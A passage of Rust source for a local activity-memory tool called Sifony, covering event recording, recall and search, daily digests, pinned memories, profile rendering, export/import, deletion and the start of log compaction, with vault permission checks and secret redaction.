    if (cfg.sink == "obsidian" || cfg.sink == "both") && !cfg.obsidian_vault.trim().is_empty() {
        sinks.push(Box::new(ObsidianSink {
            vault_path: PathBuf::from(&cfg.obsidian_vault),
            folder: cfg.obsidian_folder.clone(),
        }));
    }
    sinks
}

fn is_recent_duplicate(ev: &Event, log_dir: &Path) -> bool {
    let file = log_dir.join(format!("{}.jsonl", date_for_ts(ev.t)));
    if !file.is_file() {
        return false;
    }
    let mut is_dup = false;
    let _ = read_lines_reverse(&file, |line| {
        if let Ok(prev) = serde_json::from_str::<Event>(line) {
            if prev.h == ev.h
                && prev.p == ev.p
                && prev.a == ev.a
                && prev.x == ev.x
                && prev.s == ev.s
                && prev.v == ev.v
                && (ev.t - prev.t).abs() <= WRITE_DEDUP_SECS
            {
                is_dup = true;
            }
        }
        false // check only the single most recent line
    });
    is_dup
}

#[allow(clippy::too_many_arguments)]
pub fn record_event(
    host: &str,
    tool_name: &str,
    args: Option<&Value>,
    status: &str,
    project: Option<&str>,
    vault: Option<&str>,
    home: Option<&Path>,
    config_override: Option<&SifonyConfig>,
) -> Option<Event> {
    let owned_cfg;
    let cfg = match config_override {
        Some(c) => c,
        None => {
            owned_cfg = load_config(home);
            &owned_cfg
        }
    };

    let _ = record_metric("hook_call", 1, Some(host), None, None, home);
    if cfg.ignore_reads && is_read_only_event(tool_name, args) {
        let _ = record_metric("record_skip", 1, Some(host), None, None, home);
        return None;
    }
    let norm_vault = match normalize_vault(vault) {
        Ok(v) => v,
        Err(_) => {
            let _ = record_metric(
                "record_err",
                1,
                Some(host),
                Some("invalid_input"),
                None,
                home,
            );
            return None;
        }
    };
    if !can_access_vault(Some(host), &norm_vault, "write", home) {
        let _ = record_metric(
            "record_err",
            1,
            Some(host),
            Some("permission_denied"),
            None,
            home,
        );
        return None;
    }
    let ev = match build_event(
        host,
        tool_name,
        args,
        status,
        project,
        Some(&norm_vault),
        None,
        cfg.max_target_len,
    ) {
        Ok(e) => e,
        Err(_) => {
            let _ = record_metric(
                "record_err",
                1,
                Some(host),
                Some("invalid_input"),
                None,
                home,
            );
            return None;
        }
    };
    let raw_target = extract_target(args, 4096);
    if is_ignored_target(&raw_target, home) || is_ignored_target(&ev.x, home) {
        let _ = record_metric("record_skip", 1, Some(host), None, None, home);
        return None;
    }
    if cfg.sink == "jsonl" || cfg.sink == "both" {
        let log_dir = if cfg.log_dir.trim().is_empty() {
            default_log_dir(home)
        } else {
            PathBuf::from(&cfg.log_dir)
        };
        if is_recent_duplicate(&ev, &log_dir) {
            let _ = record_metric("record_skip", 1, Some(host), None, None, home);
            return None;
        }
    }

    let mut wrote_any = false;
    for sink in configured_sinks(cfg, home) {
        if sink.write(&ev) {
            wrote_any = true;
        }
    }
    if wrote_any {
        let _ = record_metric("record_ok", 1, Some(host), None, None, home);
    } else {
        let _ = record_metric("record_err", 1, Some(host), Some("io_error"), None, home);
    }
    Some(ev)
}

// ── Reverse tail reader & Recall / Search ───────────────────────────

fn read_lines_reverse(path: &Path, mut on_line: impl FnMut(&str) -> bool) -> std::io::Result<()> {
    let mut fh = File::open(path)?;
    let mut pos = fh.seek(SeekFrom::End(0))?;
    let mut buffer: Vec<u8> = Vec::new();
    const CHUNK: u64 = 8192;

    while pos > 0 {
        let read_size = CHUNK.min(pos);
        pos -= read_size;
        fh.seek(SeekFrom::Start(pos))?;
        let mut chunk = vec![0u8; read_size as usize];
        fh.read_exact(&mut chunk)?;
        chunk.extend_from_slice(&buffer);
        buffer = chunk;

        let parts: Vec<&[u8]> = buffer.split(|&b| b == b'\n').collect();
        for raw_line in parts[1..].iter().rev() {
            let text = String::from_utf8_lossy(raw_line);
            let trimmed = text.trim();
            if !trimmed.is_empty() && !on_line(trimmed) {
                return Ok(());
            }
        }
        buffer = parts[0].to_vec();
    }
    if !buffer.is_empty() {
        let text = String::from_utf8_lossy(&buffer);
        let trimmed = text.trim();
        if !trimmed.is_empty() {
            let _ = on_line(trimmed);
        }
    }
    Ok(())
}

#[allow(clippy::too_many_arguments)]
fn recall_events_inner(
    limit: usize,
    project: Option<&str>,
    host: Option<&str>,
    query: Option<&str>,
    vault: Option<&str>,
    caller_host: Option<&str>,
    days: usize,
    home: Option<&Path>,
    log_dir_override: Option<&Path>,
    is_search: bool,
) -> Vec<Event> {
    let target_limit = limit.max(1);
    let target_days = days.max(1);
    let metric_host = caller_host.or(host);
    let log_dir = resolve_log_dir(home, log_dir_override);
    if !log_dir.is_dir() {
        let name = if is_search {
            "search_miss"
        } else {
            "recall_miss"
        };
        let _ = record_metric(name, 1, metric_host, None, None, home);
        return Vec::new();
    }

    let mut files: Vec<PathBuf> = fs::read_dir(&log_dir)
        .ok()
        .into_iter()
        .flatten()
        .filter_map(|e| e.ok().map(|x| x.path()))
        .filter(|p| {
            is_regular_non_symlink(p) && p.extension().and_then(|s| s.to_str()) == Some("jsonl")
        })
        .collect();
    files.sort_by(|a, b| b.file_name().cmp(&a.file_name()));
    files.truncate(target_days);

    let proj_f = project
        .map(|s| s.trim().to_ascii_lowercase())
        .filter(|s| !s.is_empty());
    let host_f = host
        .map(|s| s.trim().to_ascii_lowercase())
        .filter(|s| !s.is_empty());
    let query_f = query
        .map(|s| s.trim().to_ascii_lowercase())
        .filter(|s| !s.is_empty());
    let vault_f = vault.and_then(|v| normalize_vault(Some(v)).ok());
    let policy = if caller_host.is_some() {
        load_vault_policy(home)
    } else {
        VaultPolicy::new()
    };

    let mut results = Vec::new();
    for file in files {
        let _ = read_lines_reverse(&file, |line| {
            let Ok(ev) = serde_json::from_str::<Event>(line) else {
                return true;
            };
            let ev_vault =
                ev.v.as_deref()
                    .unwrap_or(DEFAULT_VAULT)
                    .to_ascii_lowercase();
            if let Some(vf) = &vault_f {
                if &ev_vault != vf {
                    return true;
                }
            }
            if caller_host.is_some()
                && !can_access_with_policy(&policy, caller_host, &ev_vault, "read")
            {
                return true;
            }
            if let Some(hf) = &host_f {
                if ev.h.to_ascii_lowercase() != *hf {
                    return true;
                }
            }
            if let Some(pf) = &proj_f {
                if !ev.p.to_ascii_lowercase().contains(pf) {
                    return true;
                }
            }
            if let Some(qf) = &query_f {
                let hay = format!("{} {} {} {} {}", ev.h, ev.p, ev.a, ev.x, ev_vault)
                    .to_ascii_lowercase();
                if !hay.contains(qf) {
                    return true;
                }
            }
            results.push(ev);
            results.len() < target_limit
        });
        if results.len() >= target_limit {
            break;
        }
    }
    let metric_name = match (is_search, results.is_empty()) {
        (true, false) => "search_hit",
        (true, true) => "search_miss",
        (false, false) => "recall_hit",
        (false, true) => "recall_miss",
    };
    let _ = record_metric(metric_name, 1, metric_host, None, None, home);
    results
}

fn is_regular_non_symlink(p: &Path) -> bool {
    fs::symlink_metadata(p)
        .map(|m| m.file_type().is_file())
        .unwrap_or(false)
}

#[allow(clippy::too_many_arguments)]
pub fn recall_events(
    limit: usize,
    project: Option<&str>,
    host: Option<&str>,
    query: Option<&str>,
    vault: Option<&str>,
    caller_host: Option<&str>,
    days: usize,
    home: Option<&Path>,
    log_dir_override: Option<&Path>,
) -> Vec<Event> {
    recall_events_inner(
        limit,
        project,
        host,
        query,
        vault,
        caller_host,
        days,
        home,
        log_dir_override,
        false,
    )
}

#[allow(clippy::too_many_arguments)]
pub fn search_events(
    query: &str,
    limit: usize,
    project: Option<&str>,
    host: Option<&str>,
    vault: Option<&str>,
    caller_host: Option<&str>,
    days: usize,
    home: Option<&Path>,
    log_dir_override: Option<&Path>,
) -> Vec<Event> {
    recall_events_inner(
        limit,
        project,
        host,
        Some(query),
        vault,
        caller_host,
        days,
        home,
        log_dir_override,
        true,
    )
}

// ── Digest ──────────────────────────────────────────────────────────

fn map_to_items(map: BTreeMap<(String, String, String), usize>, limit: usize) -> Vec<DigestItem> {
    map.into_iter()
        .take(limit)
        .map(|((project, action, target), count)| DigestItem {
            project,
            action,
            target,
            count,
        })
        .collect()
}

pub fn build_digest(
    date_str: Option<&str>,
    home: Option<&Path>,
    log_dir_override: Option<&Path>,
) -> Result<Digest, String> {
    build_digest_for_host(date_str, home, log_dir_override, None)
}

pub fn build_digest_for_host(
    date_str: Option<&str>,
    home: Option<&Path>,
    log_dir_override: Option<&Path>,
    caller_host: Option<&str>,
) -> Result<Digest, String> {
    let target_date = match date_str {
        Some(d) => validate_date_str(d)?,
        None => today_date_str(),
    };
    let log_dir = resolve_log_dir(home, log_dir_override);
    let log_file = log_dir.join(format!("{target_date}.jsonl"));
    let policy = if caller_host.is_some() {
        load_vault_policy(home)
    } else {
        VaultPolicy::new()
    };

    let mut by_host: BTreeMap<String, usize> = BTreeMap::new();
    let mut by_project: BTreeMap<String, usize> = BTreeMap::new();
    let mut by_action: BTreeMap<String, usize> = BTreeMap::new();
    let mut targets: Vec<String> = Vec::new();
    let mut seen_targets: HashSet<String> = HashSet::new();
    let mut completed: BTreeMap<(String, String, String), usize> = BTreeMap::new();
    let mut pending: BTreeMap<(String, String, String), usize> = BTreeMap::new();
    let mut error_items: BTreeMap<(String, String, String), usize> = BTreeMap::new();
    let mut total = 0usize;
    let mut errors = 0usize;

    if is_regular_non_symlink(&log_file) {
        if let Ok(file) = File::open(&log_file) {
            for raw in BufReader::new(file).lines().map_while(Result::ok) {
                let line = raw.trim();
                if line.is_empty() {
                    continue;
                }
                let Ok(ev) = serde_json::from_str::<Event>(line) else {
                    continue;
                };
                if caller_host.is_some() {
                    let ev_vault = ev.v.as_deref().unwrap_or(DEFAULT_VAULT);
                    if !can_access_with_policy(&policy, caller_host, ev_vault, "read") {
                        continue;
                    }
                }
                total += 1;
                *by_host.entry(ev.h.clone()).or_insert(0) += 1;
                *by_project.entry(ev.p.clone()).or_insert(0) += 1;
                *by_action.entry(ev.a.clone()).or_insert(0) += 1;
                if !ev.x.is_empty()
                    && seen_targets.len() < MAX_DIGEST_TARGETS
                    && seen_targets.insert(ev.x.clone())
                {
                    targets.push(ev.x.clone());
                }
                let key = (
                    ev.p,
                    ev.a.clone(),
                    if ev.x.is_empty() { ev.a.clone() } else { ev.x },
                );
                if ev.s == "err" {
                    errors += 1;
                    *error_items.entry(key).or_insert(0) += 1;
                } else if PENDING_ACTIONS.contains(&ev.a.to_ascii_lowercase().as_str()) {
                    *pending.entry(key).or_insert(0) += 1;
                } else {
                    *completed.entry(key).or_insert(0) += 1;
                }
            }
        }
    }

    let completed_items = map_to_items(completed, MAX_DIGEST_ITEMS);
    let pending_items = map_to_items(pending, MAX_DIGEST_ITEMS);
    let err_items = map_to_items(error_items, MAX_DIGEST_ITEMS);
    let completed_count: u64 = completed_items.iter().map(|i| i.count as u64).sum();
    let pending_count: u64 = pending_items.iter().map(|i| i.count as u64).sum();
    let err_count: u64 = err_items.iter().map(|i| i.count as u64).sum();
    let _ = record_metric("digest_ok", 1, None, None, None, home);
    if completed_count > 0 {
        let _ = record_metric(
            "digest_completed",
            completed_count as usize,
            None,
            None,
            None,
            home,
        );
    }
    if pending_count > 0 {
        let _ = record_metric(
            "digest_pending",
            pending_count as usize,
            None,
            None,
            None,
            home,
        );
    }
    if err_count > 0 {
        let _ = record_metric(
            "digest_error_items",
            err_count as usize,
            None,
            None,
            None,
            home,
        );
    }

    Ok(Digest {
        date: target_date,
        log_file: log_file.to_string_lossy().into_owned(),
        total_events: total,
        errors,
        by_host,
        by_project,
        by_action,
        targets,
        completed: completed_items,
        pending: pending_items,
        error_items: err_items,
    })
}

pub fn format_digest(d: &Digest) -> String {
    let mut lines = vec![format!(
        "Sifony Digest — {} ({} events, {} errors)",
        d.date, d.total_events, d.errors
    )];
    if !d.by_host.is_empty() {
        let s: Vec<String> = d.by_host.iter().map(|(k, v)| format!("{k}={v}")).collect();
        lines.push(format!("By host: {}", s.join(", ")));
    }
    if !d.by_project.is_empty() {
        let s: Vec<String> = d
            .by_project
            .iter()
            .map(|(k, v)| format!("{k}={v}"))
            .collect();
        lines.push(format!("By project: {}", s.join(", ")));
    }
    for (heading, items) in [
        ("Completed / Actions:", &d.completed),
        ("Pending:", &d.pending),
        ("Errors:", &d.error_items),
    ] {
        if !items.is_empty() {
            lines.push(heading.to_string());
            for item in items.iter().take(20) {
                let suffix = if item.count > 1 {
                    format!(" ({}x)", item.count)
                } else {
                    String::new()
                };
                lines.push(format!(
                    "  - [{}] {}: {}{}",
                    item.project, item.action, item.target, suffix
                ));
            }
        }
    }
    lines.join("\n")
}

// ── Pinned memories ─────────────────────────────────────────────────

pub fn pin_memory(
    text: &str,
    project: Option<&str>,
    vault: Option<&str>,
    tags: &[String],
    home: Option<&Path>,
) -> Result<PinnedEntry, String> {
    let collapsed = text.split_whitespace().collect::<Vec<_>>().join(" ");
    let cleaned = redact_secrets(&collapsed);
    if cleaned.is_empty() {
        let _ = record_metric("pin_err", 1, None, Some("invalid_input"), None, home);
        return Err("Pinned memory text cannot be empty".to_string());
    }
    let norm_vault = match normalize_vault(vault) {
        Ok(v) => v,
        Err(e) => {
            let _ = record_metric("pin_err", 1, None, Some("invalid_input"), None, home);
            return Err(e);
        }
    };
    let cwd_name = env::current_dir()
        .ok()
        .and_then(|p| p.file_name().map(|n| n.to_string_lossy().into_owned()))
        .unwrap_or_else(|| "default".to_string());
    let proj = truncate_chars(
        project
            .filter(|s| !s.trim().is_empty())
            .unwrap_or(&cwd_name)
            .trim(),
        MAX_PROJECT_LEN,
    );
    let ts = now_unix();
    let id = sha256_hex(format!("{ts}|{proj}|{norm_vault}|{cleaned}").as_bytes())[..8].to_string();
    let norm_tags: Vec<String> = tags
        .iter()
        .map(|t| truncate_chars(&t.trim().to_ascii_lowercase(), MAX_TAG_LEN))
        .filter(|t| !t.is_empty())
        .take(MAX_TAGS)
        .collect();
    let entry = PinnedEntry {
        id,
        t: ts,
        p: proj,
        x: truncate_chars(&cleaned, MAX_PIN_LEN),
        v: if norm_vault == DEFAULT_VAULT {
            None
        } else {
            Some(norm_vault)
        },
        g: if norm_tags.is_empty() {
            None
        } else {
            Some(norm_tags)
        },
    };
    let line = serde_json::to_string(&entry).map_err(|e| e.to_string())?;
    if !append_lines_locked(&pinned_path(home), &[line], None) {
        let _ = record_metric("pin_err", 1, None, Some("io_error"), None, home);
        return Err("Failed to append pinned memory".to_string());
    }
    let _ = record_metric("pin_ok", 1, None, None, None, home);
    Ok(entry)
}

pub fn list_pinned(
    project: Option<&str>,
    vault: Option<&str>,
    limit: usize,
    home: Option<&Path>,
) -> Vec<PinnedEntry> {
    list_pinned_for_host(project, vault, limit, home, None)
}

pub fn list_pinned_for_host(
    project: Option<&str>,
    vault: Option<&str>,
    limit: usize,
    home: Option<&Path>,
    caller_host: Option<&str>,
) -> Vec<PinnedEntry> {
    let path = pinned_path(home);
    if !path.is_file() {
        return Vec::new();
    }
    let proj_f = project
        .map(|s| s.trim().to_ascii_lowercase())
        .filter(|s| !s.is_empty());
    let vault_f = vault.and_then(|v| normalize_vault(Some(v)).ok());
    let policy = if caller_host.is_some() {
        load_vault_policy(home)
    } else {
        VaultPolicy::new()
    };
    let mut out = Vec::new();
    let _ = read_lines_reverse(&path, |line| {
        let Ok(item) = serde_json::from_str::<PinnedEntry>(line) else {
            return true;
        };
        let ev_vault = item
            .v
            .as_deref()
            .unwrap_or(DEFAULT_VAULT)
            .to_ascii_lowercase();
        if caller_host.is_some() && !can_access_with_policy(&policy, caller_host, &ev_vault, "read")
        {
            return true;
        }
        if let Some(vf) = &vault_f {
            if &ev_vault != vf {
                return true;
            }
        }
        if let Some(pf) = &proj_f {
            if !item.p.to_ascii_lowercase().contains(pf) {
                return true;
            }
        }
        out.push(item);
        out.len() < limit.max(1)
    });
    out
}

pub fn unpin_memory(pin_id: &str, home: Option<&Path>) -> bool {
    let target = pin_id.trim().to_ascii_lowercase();
    let path = pinned_path(home);
    if target.is_empty() || !path.is_file() {
        return false;
    }
    let Ok(raw) = fs::read_to_string(&path) else {
        return false;
    };
    let mut kept = Vec::new();
    let mut removed = false;
    for line in raw.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() {
            continue;
        }
        if let Ok(item) = serde_json::from_str::<PinnedEntry>(trimmed) {
            if item.id.to_ascii_lowercase() == target {
                removed = true;
                continue;
            }
        }
        kept.push(trimmed.to_string());
    }
    if removed {
        let content = if kept.is_empty() {
            String::new()
        } else {
            format!("{}\n", kept.join("\n"))
        };
        let _ = atomic_write(&path, &content);
        let _ = record_metric("unpin_ok", 1, None, None, None, home);
    } else {
        let _ = record_metric("unpin_err", 1, None, Some("not_found"), None, home);
    }
    removed
}

// ── Profile (`profile.jsonl` -> rendered `profile.md`) ──────────────

pub fn set_profile(
    key: &str,
    value: &str,
    project: Option<&str>,
    home: Option<&Path>,
) -> Result<ProfileEntry, String> {
    let k = key.trim().to_ascii_lowercase();
    if k.is_empty() || k.len() > MAX_PROFILE_KEY_LEN {
        let _ = record_metric("profile_err", 1, None, Some("invalid_input"), None, home);
        return Err(format!(
            "Profile key must be 1-{MAX_PROFILE_KEY_LEN} characters"
        ));
    }
    let v = redact_secrets(&value.split_whitespace().collect::<Vec<_>>().join(" "));
    if v.is_empty() {
        let _ = record_metric("profile_err", 1, None, Some("invalid_input"), None, home);
        return Err("Profile value cannot be empty".to_string());
    }
    let entry = ProfileEntry {
        k,
        v: truncate_chars(&v, MAX_PROFILE_VALUE_LEN),
        p: project
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty()),
        t: now_unix(),
    };
    let line = serde_json::to_string(&entry).map_err(|e| e.to_string())?;
    if !append_lines_locked(&profile_path(home), &[line], None) {
        let _ = record_metric("profile_err", 1, None, Some("io_error"), None, home);
        return Err("Failed to write profile.jsonl".to_string());
    }
    let _ = record_metric("profile_ok", 1, None, None, None, home);
    Ok(entry)
}

/// Collapse append-only `profile.jsonl` into latest value per `(key, project)`.
pub fn list_profile(project: Option<&str>, home: Option<&Path>) -> Vec<ProfileEntry> {
    let path = profile_path(home);
    let Ok(raw) = fs::read_to_string(path) else {
        return Vec::new();
    };
    let proj_f = project
        .map(|s| s.trim().to_ascii_lowercase())
        .filter(|s| !s.is_empty());
    let mut map: BTreeMap<(String, String), ProfileEntry> = BTreeMap::new();
    for line in raw.lines() {
        let Ok(entry) = serde_json::from_str::<ProfileEntry>(line.trim()) else {
            continue;
        };
        let ep = entry.p.clone().unwrap_or_default();
        if let Some(pf) = &proj_f {
            if !ep.is_empty() && ep.to_ascii_lowercase() != *pf {
                continue;
            }
        }
        map.insert((entry.k.clone(), ep), entry);
    }
    map.into_values().collect()
}

pub fn render_profile_md(project: Option<&str>, home: Option<&Path>) -> String {
    render_profile_md_for_host(project, home, None)
}

pub fn render_profile_md_for_host(
    project: Option<&str>,
    home: Option<&Path>,
    caller_host: Option<&str>,
) -> String {
    let entries = list_profile(project, home);
    let pins = list_pinned_for_host(project, None, 10, home, caller_host);
    let mut lines = vec!["# Sifony Profile".to_string(), String::new()];
    if !entries.is_empty() {
        for e in &entries {
            let scope =
                e.p.as_deref()
                    .map(|p| format!(" ({p})"))
                    .unwrap_or_default();
            lines.push(format!("- **{}**{}: {}", e.k, scope, e.v));
        }
    }
    if !pins.is_empty() {
        if !entries.is_empty() {
            lines.push(String::new());
        }
        lines.push("## Pinned Decisions".to_string());
        for p in pins {
            lines.push(format!("- [{}] {}", p.p, p.x));
        }
    }
    lines.push(String::new());
    lines.join("\n")
}

// ── Export / Import (JSON, JSONL, gzip, Markdown + dedup) ───────────

#[allow(clippy::too_many_arguments)]
pub fn export_events(
    fmt: &str,
    project: Option<&str>,
    host: Option<&str>,
    vault: Option<&str>,
    since: Option<&str>,
    days: usize,
    limit: usize,
    home: Option<&Path>,
    log_dir_override: Option<&Path>,
) -> Result<Vec<u8>, String> {
    let norm = fmt.trim().to_ascii_lowercase();
    if !["json", "jsonl", "gz", "md", "markdown"].contains(&norm.as_str()) {
        let _ = record_metric("export_err", 1, None, Some("invalid_input"), None, home);
        return Err(format!(
            "Invalid export format '{fmt}'; expected json, jsonl, gz, or md"
        ));
    }
    let since_ts = if let Some(s) = since {
        let d = validate_date_str(s)?;
        let nd = NaiveDate::parse_from_str(&d, "%Y-%m-%d").map_err(|e| e.to_string())?;
        let dt = nd.and_hms_opt(0, 0, 0).ok_or("invalid date")?;
        Local
            .from_local_datetime(&dt)
            .single()
            .map(|x| x.timestamp())
    } else {
        None
    };

    let mut events = recall_events(
        limit,
        project,
        host,
        None,
        vault,
        None,
        days,
        home,
        log_dir_override,
    );
    events.reverse();
    if let Some(st) = since_ts {
        events.retain(|ev| ev.t >= st);
    }

    let res = match norm.as_str() {
        "json" => Ok(format!(
            "{}\n",
            serde_json::to_string_pretty(&events).map_err(|e| e.to_string())?
        )
        .into_bytes()),
        "jsonl" => {
            let mut s = String::new();
            for ev in &events {
                s.push_str(&serde_json::to_string(ev).map_err(|e| e.to_string())?);
                s.push('\n');
            }
            Ok(s.into_bytes())
        }
        "gz" => {
            let mut s = String::new();
            for ev in &events {
                s.push_str(&serde_json::to_string(ev).map_err(|e| e.to_string())?);
                s.push('\n');
            }
            let mut enc = GzEncoder::new(Vec::new(), Compression::best());
            enc.write_all(s.as_bytes()).map_err(|e| e.to_string())?;
            enc.finish().map_err(|e| e.to_string())
        }
        _ => {
            let mut lines = vec!["# Sifony Memory Export".to_string(), String::new()];
            let mut cur_date = String::new();
            for ev in &events {
                let d_str = date_for_ts(ev.t);
                let t_str = time_for_ts(ev.t);
                if d_str != cur_date {
                    cur_date = d_str.clone();
                    lines.push(format!("## {d_str}"));
                }
                let v_tag = ev.v.as_deref().map(|v| format!(":{v}")).unwrap_or_default();
                let err_tag = if ev.s == "err" { " [err]" } else { "" };
                let detail = if ev.x.is_empty() {
                    String::new()
                } else {
                    format!(": `{}`", ev.x)
                };
                lines.push(format!(
                    "- {t_str} [{}/{}{v_tag}] **{}**{detail}{err_tag}",
                    ev.h, ev.p, ev.a
                ));
            }
            lines.push(String::new());
            Ok(lines.join("\n").into_bytes())
        }
    };
    match &res {
        Ok(_) => {
            let _ = record_metric("export_ok", 1, None, None, None, home);
        }
        Err(_) => {
            let _ = record_metric("export_err", 1, None, Some("io_error"), None, home);
        }
    }
    res
}

fn load_fingerprints_for_dates(log_dir: &Path, dates: &HashSet<String>) -> HashSet<String> {
    let mut seen = HashSet::new();
    for date in dates {
        let file = log_dir.join(format!("{date}.jsonl"));
        let Ok(fh) = File::open(&file) else { continue };
        for line in BufReader::new(fh).lines().map_while(Result::ok) {
            if let Ok(ev) = serde_json::from_str::<Event>(line.trim()) {
                seen.insert(event_fingerprint(&ev));
            }
        }
    }
    seen
}

const MAX_IMPORT_BYTES: u64 = 64 * 1024 * 1024; // 64 MiB cap

pub fn import_events(
    src_path: &Path,
    vault_override: Option<&str>,
    dedup: bool,
    home: Option<&Path>,
    log_dir_override: Option<&Path>,
) -> Result<ImportSummary, String> {
    let log_dir = resolve_log_dir(home, log_dir_override);
    let meta = match fs::metadata(src_path) {
        Ok(m) => m,
        Err(e) => {
            let _ = record_metric("import_err", 1, None, Some("io_error"), None, home);
            return Err(e.to_string());
        }
    };
    if meta.len() > MAX_IMPORT_BYTES {
        let _ = record_metric("import_err", 1, None, Some("invalid_input"), None, home);
        return Err("import file exceeds 64 MiB limit".to_string());
    }
    let raw_bytes = match fs::read(src_path) {
        Ok(b) => b,
        Err(e) => {
            let _ = record_metric("import_err", 1, None, Some("io_error"), None, home);
            return Err(e.to_string());
        }
    };
    let text = if src_path
        .extension()
        .and_then(|s| s.to_str())
        .map(|s| s.eq_ignore_ascii_case("gz"))
        .unwrap_or(false)
        || (raw_bytes.len() >= 2 && raw_bytes[0] == 0x1f && raw_bytes[1] == 0x8b)
    {
        let mut dec = GzDecoder::new(&raw_bytes[..]).take(MAX_IMPORT_BYTES + 1);
        let mut s = String::new();
        dec.read_to_string(&mut s).map_err(|e| e.to_string())?;
        if s.len() as u64 > MAX_IMPORT_BYTES {
            let _ = record_metric("import_err", 1, None, Some("invalid_input"), None, home);
            return Err("decompressed import exceeds 64 MiB limit".to_string());
        }
        s
    } else {
        String::from_utf8_lossy(&raw_bytes).into_owned()
    };

    let stripped = text.trim();
    if stripped.is_empty() {
        return Ok(ImportSummary::default());
    }
    let values: Vec<Value> = if stripped.starts_with('[') {
        serde_json::from_str::<Vec<Value>>(stripped).unwrap_or_default()
    } else {
        stripped
            .lines()
            .filter_map(|l| serde_json::from_str::<Value>(l.trim()).ok())
            .collect()
    };

    let mut parsed_events = Vec::new();
    let mut dates = HashSet::new();
    for item in values {
        let Some(obj) = item.as_object() else {
            continue;
        };
        let h = obj.get("h").and_then(|v| v.as_str()).unwrap_or("import");
        let a = obj.get("a").and_then(|v| v.as_str()).unwrap_or("note");
        let p = obj.get("p").and_then(|v| v.as_str()).unwrap_or("default");
        let s = obj.get("s").and_then(|v| v.as_str()).unwrap_or("ok");
        let t = obj.get("t").and_then(|v| v.as_i64());
        let v = vault_override.or_else(|| obj.get("v").and_then(|v| v.as_str()));
        if let Ok(ev) = build_event(h, a, obj.get("x"), s, Some(p), v, t, DEFAULT_MAX_TARGET_LEN) {
            dates.insert(date_for_ts(ev.t));
            parsed_events.push(ev);
        }
    }

    // Date-scoped fingerprint lookup: O(delta) instead of scanning all history.
    let mut seen = if dedup {
        load_fingerprints_for_dates(&log_dir, &dates)
    } else {
        HashSet::new()
    };
    let mut summary = ImportSummary::default();
    for ev in parsed_events {
        let fp = event_fingerprint(&ev);
        if dedup && seen.contains(&fp) {
            summary.skipped += 1;
            continue;
        }
        if append_jsonl(&ev, &log_dir) {
            seen.insert(fp);
            summary.imported += 1;
        }
    }
    let _ = record_metric("import_ok", 1, None, None, None, home);
    Ok(summary)
}

// ── Delete ──────────────────────────────────────────────────────────

#[allow(clippy::too_many_arguments)]
pub fn delete_events(
    before: Option<&str>,
    project: Option<&str>,
    host: Option<&str>,
    vault: Option<&str>,
    contains: Option<&str>,
    dry_run: bool,
    home: Option<&Path>,
    log_dir_override: Option<&Path>,
) -> Result<usize, String> {
    if before.is_none()
        && project.is_none()
        && host.is_none()
        && vault.is_none()
        && contains.is_none()
    {
        return Err(
            "Provide at least one filter (before, project, host, vault, or contains)".to_string(),
        );
    }
    let before_date = before.map(validate_date_str).transpose()?;
    let proj_f = project.map(|s| s.trim().to_ascii_lowercase());
    let host_f = host.map(|s| s.trim().to_ascii_lowercase());
    let vault_f = vault.map(|v| normalize_vault(Some(v))).transpose()?;
    let text_f = contains.map(|s| s.trim().to_ascii_lowercase());

    let log_dir = resolve_log_dir(home, log_dir_override);
    if !log_dir.is_dir() {
        return Ok(0);
    }

    let mut files: Vec<PathBuf> = fs::read_dir(&log_dir)
        .ok()
        .into_iter()
        .flatten()
        .filter_map(|e| e.ok().map(|x| x.path()))
        .filter(|p| {
            is_regular_non_symlink(p) && p.extension().and_then(|s| s.to_str()) == Some("jsonl")
        })
        .collect();
    files.sort();

    let mut removed = 0usize;
    for path in files {
        let stem = path
            .file_stem()
            .and_then(|s| s.to_str())
            .unwrap_or("")
            .to_string();
        if let Some(bd) = &before_date {
            if !date_re().is_match(&stem) {
                continue;
            }
            if &stem >= bd
                && proj_f.is_none()
                && host_f.is_none()
                && vault_f.is_none()
                && text_f.is_none()
            {
                continue;
            }
        }
        let Ok(raw) = fs::read_to_string(&path) else {
            continue;
        };
        let mut kept = Vec::new();
        let mut file_removed = 0usize;
        for line in raw.lines() {
            let trimmed = line.trim();
            if trimmed.is_empty() {
                continue;
            }
            let Ok(ev) = serde_json::from_str::<Event>(trimmed) else {
                kept.push(trimmed.to_string());
                continue;
            };
            let mut matched = true;
            if let Some(bd) = &before_date {
                if &stem >= bd {
                    matched = false;
                }
            }
            if matched {
                if let Some(hf) = &host_f {
                    if ev.h.to_ascii_lowercase() != *hf {
                        matched = false;
                    }
                }
            }
            if matched {
                if let Some(pf) = &proj_f {
                    if !ev.p.to_ascii_lowercase().contains(pf) {
                        matched = false;
                    }
                }
            }
            if matched {
                if let Some(vf) = &vault_f {
                    if ev
                        .v
                        .as_deref()
                        .unwrap_or(DEFAULT_VAULT)
                        .to_ascii_lowercase()
                        != *vf
                    {
                        matched = false;
                    }
                }
            }
            if matched {
                if let Some(tf) = &text_f {
                    if !ev.x.to_ascii_lowercase().contains(tf) {
                        matched = false;
                    }
                }
            }
            if matched {
                file_removed += 1;
            } else {
                kept.push(trimmed.to_string());
            }
        }
        removed += file_removed;
        if file_removed > 0 && !dry_run {
            if kept.is_empty() {
                fs::remove_file(&path).map_err(|e| format!("remove log failed: {e}"))?;
            } else {
                atomic_write(&path, &format!("{}\n", kept.join("\n")))
                    .map_err(|e| format!("rewrite log failed: {e}"))?;
            }
        }
    }
    Ok(removed)
}

// ── Hot/Cold Compaction (`archive/YYYY-MM.jsonl.gz` + `digest/YYYY-MM.md`) ──

pub fn compact_logs(
    keep_days: u32,
    dry_run: bool,
    home: Option<&Path>,
    log_dir_override: Option<&Path>,
) -> Result<CompactSummary, String> {
    let log_dir = resolve_log_dir(home, log_dir_override);
    if !log_dir.is_dir() {
        return Ok(CompactSummary {
            dry_run,
            ..CompactSummary::default()
        });
    }
    let cutoff_date = (Local::now() - chrono::Duration::days(i64::from(keep_days)))
        .format("%Y-%m-%d")
        .to_string();

    let mut by_month: BTreeMap<String, Vec<PathBuf>> = BTreeMap::new();
    for entry in fs::read_dir(&log_dir).map_err(|e| e.to_string())?.flatten() {
        let path = entry.path();
        if !is_regular_non_symlink(&path)
            || path.extension().and_then(|s| s.to_str()) != Some("jsonl")
        {
            continue;
        }
        let stem = path.file_stem().and_then(|s| s.to_str()).unwrap_or("");
        if !date_re().is_match(stem) || stem >= cutoff_date.as_str() {
            continue;
        }
        let month = stem[..7].to_string();
        by_month.entry(month).or_default().push(path);
    }

    let mut summary = CompactSummary {
        dry_run,
